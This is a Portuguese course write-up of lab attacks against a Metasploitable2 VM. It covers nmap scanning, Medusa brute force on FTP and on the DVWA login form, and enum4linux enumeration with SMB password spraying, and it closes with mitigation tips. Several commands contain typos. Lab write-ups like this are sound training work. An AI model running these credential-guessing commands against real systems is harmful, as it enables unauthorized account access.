# Cyberseguranca-DIO
Primeiro Desafio proposto no curso de cybersegunraça da DIO, que consiste em Documentar ataques simulados: força bruta em FTP, automação de tentativas em formulário web (DVWA) e password spraying em SMB com enumeração de usuários.

PASSOS DA EXECUÇÃO

1 – Configuração do ambiente
Inicialmente, foi preparado o ambiente para a aprendizagem, o que consistiu na instalação e configuração de duas maquina viruais no Virtual}Box. A primeira, a maquina usada como “vitima” dos ataques, o Metasploitable2-Linux . A segunda, que foi usada para efetuar os ataques: Kali 2026-3.
A maquina objeto do ataque, foi configurada com o ip 10.0.0.135com a placa de rede em modo bridge (o que foi constatado com o comando ifconfig) . Este ip foi utilizado em todos os ataques.
Antes dos ataques, foi torado um snapshot desta maquina, para preservar a instalação e configuração original.
Foi em seguida usada a ferramenta nmap para verificar se os serviços a serem atacados estavam de fato rodando e.

2-Ataque simulado de força bruta em servidor ftp
Primeiro, foi verificado a possibilidade de o alvo ser encontrado na rede, com o comando:
ping -c 3 10.0.0.135       (o paramentro  -c 3, representa  quantidade de pacotes enviados)
Em seguida foi usado o nmap para verificar se os serviços a serem atacados estavam de fato rodando.
	nmap -sV -p 21,22,88,445,139 10.0.0.135
A saíde deste comando demonstrou que estava rodando o serviço ftp na maquina alvo. 
Em seguida foi testado se havia resposta à tentativa de conexão:
	ftp 10.0.0.135
Comando que resultou em resposta positiva do servidor.
Passou-se em seguida a cria o arquivo de usuário e senhas mais prováveis a terem sucesso ao ataque de força bruta com a ferramenta medusa.
Comandos usados:
	echo -e "user\msfadmin\nadmin\nroot" > users.txt
	echo -e "123456\npassword\nquerty\msfadmin" > pass.txt
Em seguida, o ataque propriamente dito:
	medusa -h ip -U users.txt -P pass.txt -M ftp -t 6
Na saída deste comando, foi observado que o servidor permitia conexão com o usuário: msfadmin   senha: msfadmin

3-Ataque simulado em formulário web (DVWA)
Inicialmente foi testado a existência do serviço com o comando: http://10.0.0.135/login.php
Concluido que o serviço estava ativo, passei à criação dos arquivos de usuários e senhas para os testes:
	echo -e "user\nmsfadmin\nadmin\nroot" > users.txt	
	echo -e "123456\npassword\nquerty\nmsfadmin" > pass.txt
Em seguida, a execução das tentativas de conexão com os usuários e senhas dos listados nos arquivos criados:
	medusa -h 10.0.0.135 -U users.txt -P pass.txt -M http -m  PAGE:'/dvwa/login.php' -m FORM:'username=^USER^&password=^PASS^&login=Login' -m 'FAIL=Login failed' -t 6
Com a análise do resultado do comando acima, anotou-se que a conexão é possível com o uso de usuário:admin e senha:password.
Isto foi testado preenchendo o formulário com esses dados, o que resultou no sucesso da autenticação.



4-Ataques simulados com password spraying em SMB
Inicialmente, foi feita enumeração de usuários  no servidor SMB, gravando a saída do comando em um arquivo para leitura posterior:
	enum4linux -a 10.0.0.135 | tee enum4_output.txt
Para ler detalhadamente a saída do comando:
	less enu4_output.txt
Em seguida, foram criados os arquivos de usuários e senhas para testar:
	echo -e "user\nmfsadmin\nservice" > smb_users.txt
	echo -e "password\n123456\nWelcome123\nmfsadmin" > senhas_spray.txt
Com os arquivos criados, passou-se ao ataque:
	medusa -h 10.0.0.135 -U smb_users.txt -P  senhas_pray.txt -M smb -t 2 -T 90
Finalizando com o teste baseado no resuado do ataque:
	smbclient -L //10.0.0.135 -U msfadmin

5-Recomendações para Mitigação:
Aplicar controles de seguranca no nível estrutural e comportamental
Bloqueio de múltiplas tentativas de conexão por ip
Politicas de senhas fortes
Autenticação multifator
Bloqueio de tentativas repetidas
Monitoramento inteligentes
Segmentação de rede para não expor serviços internos
Auditorias regulares


